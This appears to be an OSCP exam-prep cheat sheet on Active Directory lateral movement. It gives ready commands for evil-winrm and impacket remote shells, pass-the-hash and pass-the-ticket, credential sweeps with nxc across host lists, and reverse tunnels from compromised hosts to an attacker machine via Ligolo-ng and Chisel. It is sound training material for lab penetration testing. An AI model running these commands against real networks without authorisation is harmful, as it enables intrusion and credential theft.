---
tags: [oscp, active-directory, lateral-movement, pivoting]
aliases: [Lateral Movement, Pass-the-Hash, Pass-the-Ticket, Pivoting, Tunneling]
---

# :LiMoveHorizontal: Lateral Movement

Back to [[00 - AD Playbook (Assumed Breach)]]

Getting a shell on the next host, reusing credentials, and tunnelling to hosts you cannot reach directly. The engine of this whole phase is **the sweep** - re-run it after every new credential.

## :LiTerminal: Get A Shell / Run Commands

Try in this order; they use different Windows services.

```bash
:: WinRM - cleanest shell (user must be in Remote Management Users)
evil-winrm -i $TARGET -u $USER -p "$PASS"

evil-winrm -i $TARGET -u $USER -H $NTHASH

:: Impacket exec (need local admin) - psexec, then wmiexec, then smbexec
impacket-psexec $DOMAIN/$USER:"$PASS"@$TARGET

impacket-wmiexec $DOMAIN/$USER:"$PASS"@$TARGET

impacket-smbexec $DOMAIN/$USER:"$PASS"@$TARGET

:: RDP (GUI)
xfreerdp /u:$USER /p:"$PASS" /v:$TARGET /cert:ignore
```

## :LiKeySquare: Pass Credentials (No Plaintext Needed)

```bash
:: Pass-the-Hash into any impacket tool / nxc / evil-winrm
impacket-wmiexec -hashes :$NTHASH $DOMAIN/$USER@$TARGET

:: Overpass-the-Hash - turn an NT hash into a Kerberos TGT
impacket-getTGT $DOMAIN/$USER -hashes :$NTHASH
export KRB5CCNAME=$USER.ccache
impacket-wmiexec -k -no-pass $DOMAIN/$USER@target.corp.local

:: Pass-the-Ticket - use a .ccache you obtained
export KRB5CCNAME=ticket.ccache
impacket-psexec -k -no-pass $DOMAIN/$USER@target.corp.local

:: RDP with a hash
xfreerdp /u:$USER /pth:$NTHASH /v:$TARGET /cert:ignore
```

## :LiRadar: The Sweep (Re-Run Every Time)

```bash
:: Every credential you own against every host - (Pwn3d!) = you own it
nxc smb targets.txt -u $USER -p "$PASS" --continue-on-success

nxc smb targets.txt -u $USER -H $NTHASH --continue-on-success
```

On any shell, loot it then feed new creds back to the sweep: [[02 - Credential Access]].

## :LiRoute: Pivoting (Host Reachable Only From A Shell)

If a compromised host has a second NIC onto a subnet your Kali cannot reach, tunnel through it.

```bash
:: Ligolo-ng (preferred) - on Kali:
sudo ip tuntap add user $(whoami) mode tun ligolo
sudo ip link set ligolo up
./proxy -selfcert

:: On the compromised host:
.\agent.exe -connect KALI_IP:11601 -ignore-cert

:: Back on Kali: pick the session, then route the internal subnet
sudo ip route add 172.16.x.0/24 dev ligolo
```

```bash
:: Chisel + proxychains (fallback) - on Kali:
./chisel server -p 8000 --reverse

:: On the host:
.\chisel.exe client KALI_IP:8000 R:socks

:: On Kali (proxychains set to socks5 127.0.0.1 1080):
proxychains nxc smb 172.16.x.10
```

```bash
:: Single port forward over SSH (when you only need one service)
ssh -L 445:172.16.x.10:445 user@PIVOT
```

## :LiFlag: Find The Proof Flags

```powershell
:: Low-priv flag (standalone boxes)
type C:\Users\<user>\Desktop\local.txt

:: Root / AD flag
type C:\Users\Administrator\Desktop\proof.txt
```

Screenshot `type proof.txt` with `whoami` and `ipconfig` visible.

## :LiRepeat: Next

- Loot the new host for creds: [[02 - Credential Access]]
- Reached a DA-equivalent: [[05 - Domain Dominance]]
